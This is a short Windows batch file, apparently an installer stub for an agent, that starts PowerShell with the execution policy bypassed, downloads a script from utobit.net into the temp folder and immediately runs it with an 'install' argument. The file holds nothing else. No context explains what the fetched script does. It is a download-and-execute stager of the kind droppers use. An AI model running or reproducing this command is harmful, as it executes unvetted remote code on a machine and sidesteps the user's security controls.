@echo off
powershell -NoProfile -ExecutionPolicy Bypass -Command "[Net.ServicePointManager]::SecurityProtocol='Tls12';$f=Join-Path $env:TEMP 'ipchal_bid.ps1';(New-Object Net.WebClient).DownloadFile('https://utobit.net/bid/agent/bid.ps1',$f);& $f install"
